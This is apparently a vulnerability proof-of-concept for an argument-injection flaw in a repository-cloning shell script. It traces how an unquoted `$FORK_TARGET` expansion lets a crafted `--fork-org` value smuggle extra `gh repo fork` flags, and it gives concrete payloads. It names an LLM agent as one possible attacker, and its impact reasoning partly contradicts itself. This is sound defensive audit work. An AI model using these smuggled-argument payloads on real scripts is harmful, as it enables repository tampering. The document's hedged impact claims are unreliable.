# PoC: VULN-001 — CWE-78 Argument Injection via Unquoted `$FORK_TARGET` Expansion

## Summary

`clone_repo.sh` line 44 expands `$FORK_TARGET` without quotes. Since
`$FORK_TARGET` is constructed from `$FORK_ORG` (attacker-controlled via
CLI `$2`) at line 40, shell word-splitting allows the attacker to inject
additional `gh repo fork` flags.

## Static Data Flow Trace

```
1. ENTRY: Attacker (operator or LLM agent) invokes:
     bash clone_repo.sh https://github.com/victim/target .work/clone --fork \
       --fork-org "safe-org -- --repo attacker/evil-repo --fork-name evil"

   -> clone_repo.sh:20   FORK_ORG="$2"  (raw assignment, no validation)

2. PROPAGATION: `FORK_ORG` stored verbatim:
   -> clone_repo.sh:40   FORK_TARGET="--org $FORK_ORG"
   (the outer quotes of FORK_TARGET's assignment prevent immediate
    splitting, but the string now contains injected tokens)

3. SINK: Unquoted expansion triggers word-splitting:
   -> clone_repo.sh:44
     GH_HOST="$GH_HOST" gh repo fork "$OWNER_REPO" --fork-name "$FORK_REPO_NAME" $FORK_TARGET --clone=false
   ^^^ $FORK_TARGET is NOT in quotes — shell splits it into:
     ["--org", "safe-org", "--", "--repo", "attacker/evil-repo", "--fork-name", "evil"]

4. IMPACT: The `gh repo fork --` (option terminator) causes gh to stop
   parsing further flags, effectively:
   - The fork is created in `safe-org` (first token — looks benign), OR
   - If gh honors `--repo` after `--`, the fork target is redirected to
     `attacker/evil-repo`, creating the attacker's copy of the victim repo.

   Concrete impact: the LLM agent's next `git clone` on line 96 uses
   `FORK_FULL` derived from `$FORK_ORG/$FORK_REPO_NAME` (lines 48-50).
   If the attacker also controls `$FORK_ORG` to contain slashes or spaces
   that break the path computation, subsequent `git clone` may fail or
   clone from the attacker-controlled URL.
```

## Concrete Payload

Given `clone_repo.sh` is invoked with:
```
REPO_URL=https://github.com/victim/legit-target
FORK_ORG="myorg --repo attacker/evil"
```

The resulting shell tokenization at line 44 is:
```
gh repo fork "victim/legit-target" --fork-name "legit-target" \
  --org myorg --repo attacker/evil --clone=false
```

`gh repo fork` processes `--repo attacker/evil` as its own flag → forks
`attacker/evil` instead of `victim/legit-target`. This is classic
CWE-78 argument injection via shell word-splitting.

## Why No Defenses Prevent This

- Line 20: `FORK_ORG="$2"` — raw assignment, no regex validation.
- Line 40: `FORK_TARGET="--org $FORK_ORG"` — string concat is intentional
  (conditional presence of `--org`). Outer quotes protect only at
  assignment time.
- Line 44: `$FORK_TARGET` — **no quotes**, no `--` separator, no shell
  `set -o noglob`, no `eval` guard.
- `set -euo pipefail` at line 2 — does not prevent word-splitting.

## Severity

Medium. Attacker is local/operator or LLM agent reading `config.json`.
No unauthenticated RCE; limited to `gh repo fork` flag injection.
